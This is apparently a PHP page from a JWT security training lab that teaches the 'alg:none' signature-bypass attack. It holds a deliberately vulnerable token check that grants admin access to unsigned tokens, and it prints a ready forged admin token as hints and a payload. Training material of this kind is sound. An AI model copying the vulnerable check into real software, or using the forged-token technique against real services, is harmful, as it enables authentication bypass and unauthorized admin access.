<?php
$__labNum=5;
require_once __DIR__.'/../../config/config.php';
$flag='JWT{4lg_n0n3_byp4ss}';$hasFlag=false;$result=null;$err='';
function b64d($s){
    $s=str_replace(['-','_'],['+','/'],$s);
    $p=strlen($s)%4;if($p)$s.=str_repeat('=',(4-$p));
    $d=base64_decode($s);return $d?json_decode($d,true):null;
}
if(!empty($_POST['token'])){
    $t=trim($_POST['token']);$p=explode('.',$t);
    if(count($p)===3){
        $h=b64d($p[0]);$py=b64d($p[1]);
        $alg=strtolower($h['alg']??'');$role=strtolower($py['role']??'');
        if(in_array($alg,['none','','null'])&&in_array($role,['admin','administrator'])){
            $hasFlag=true;$result='alg:none accepted!\nrole: '.$py['role'].'\n\nAdmin access granted!';
        }elseif(in_array($alg,['none','','null'])){
            $result='alg:none OK! But role='.$role.' -- admin ku bedel!';
        }else{
            $result='alg='.$alg.' -- "none" ku bedel!';
        }
    }else{$err='Token format khaldan! header.payload. (empty sig)';}
}
?><!DOCTYPE html><html><head><meta charset="UTF-8"><title>Lab 5 &#8212; SomJWT</title><style>*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',sans-serif;background:#07050f;color:#f5f3ff;min-height:100vh}
nav{background:#0e0a1a;border-bottom:1px solid #2a1f4a;padding:.8rem 1.5rem;display:flex;justify-content:space-between;align-items:center}
.brand{color:#8b5cf6;font-weight:800;font-size:.95rem}
.back{color:#6d28d9;font-size:.82rem;text-decoration:none}.back:hover{color:#8b5cf6}
.wrap{max-width:860px;margin:2rem auto;padding:0 1.5rem}
.hint{background:rgba(139,92,246,.07);border:1px solid rgba(139,92,246,.3);border-radius:10px;padding:.9rem 1.1rem;margin-bottom:1rem;font-size:.82rem;color:#c4b5fd;line-height:1.8}
.hint code{background:#160f2a;padding:1px 7px;border-radius:4px;font-family:monospace;font-size:.72rem;color:#a78bfa;cursor:pointer}
.card{background:#100d1e;border:1px solid #2a1f4a;border-radius:10px;padding:1.2rem;margin-bottom:.8rem}
.card h3{font-size:.88rem;font-weight:700;margin-bottom:.8rem;color:#6d28d9}
label{display:block;font-size:.72rem;color:#6d28d9;margin-bottom:4px;text-transform:uppercase;letter-spacing:.04em}
input,textarea{width:100%;padding:9px 12px;background:#07050f;border:1px solid #2a1f4a;border-radius:7px;color:#f5f3ff;font-family:monospace;font-size:.88rem;outline:none}
input:focus,textarea:focus{border-color:#8b5cf6;box-shadow:0 0 0 3px rgba(139,92,246,.15)}
textarea{height:90px;resize:vertical}
.btn{margin-top:.6rem;padding:9px 22px;background:#8b5cf6;color:#fff;border:none;border-radius:7px;cursor:pointer;font-weight:600;font-size:.85rem}
.btn:hover{background:#7c3aed}
.result{background:#030208;border:1px solid #2a1f4a;border-radius:8px;padding:1rem;margin-top:.8rem;font-family:monospace;font-size:.84rem;color:#c4b5fd;white-space:pre-wrap;word-break:break-all;line-height:1.7}
.err{background:rgba(139,92,246,.08);border:1px solid rgba(139,92,246,.2);color:#c4b5fd;padding:.6rem 1rem;border-radius:7px;font-size:.82rem;margin-top:.6rem}
.flag-box{background:rgba(16,185,129,.1);border:2px solid #10b981;border-radius:10px;padding:1.2rem;margin-top:.8rem;text-align:center}
.flag-lbl{color:#065f46;font-size:.72rem;text-transform:uppercase;letter-spacing:.08em;margin-bottom:6px}
.flag-val{color:#10b981;font-family:monospace;font-size:1.1rem;font-weight:800}
.claim{display:inline-flex;gap:4px;background:#160f2a;border:1px solid #2a1f4a;border-radius:6px;padding:3px 10px;margin:2px;font-size:.78rem;font-family:monospace}
.ck{color:#a78bfa}.cv{color:#10b981}</style></head><body><nav><span class="brand">&#128272; SomJWT Lab 5: Algorithm None Attack</span><a href="javascript:history.back()" class="back">&#8592; Back</a></nav><div class="wrap">
  <div class="hint">&#9760; alg: HS256 &#8594; "none" bedel. role: user &#8594; "admin". Signature tuur!<br>
    Token: <code onclick="document.querySelector('textarea').value=this.textContent">eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.</code></div>
  <div class="card"><h3>&#128128; Forged Token (alg:none)</h3>
    <form method="POST">
      <label>Token (trailing dot, no signature)</label>
      <textarea name="token" placeholder="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0."><?= h($_POST['token']??'') ?></textarea>
      <button class="btn">Submit &#8594;</button>
    </form>
  </div>
  <?php if($err):?><div class="err">&#10060; <?= h($err) ?></div>
  <?php elseif($result):?>
  <div class="card"><h3>&#128225; Server Response</h3>
    <div class="result"><?= nl2br(h($result)) ?></div>
    <?php if($hasFlag):?><div class="flag-box"><div class="flag-lbl">&#128681; Algorithm None Bypass!</div><div class="flag-val"><?= $flag ?></div></div><?php endif;?>
  </div><?php endif;?>
  <div class="card" style="border-color:#160f2a"><h3 style="color:#a78bfa">&#128218; Payload</h3>
    <div class="result">Header (alg:none): eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
Payload (role:admin): eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0
Full token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.
                             ^ empty signature!</div>
  </div>
</div><script>document.cookie="flag=JWT{4lg_n0n3_byp4ss};path=/";</script></body></html>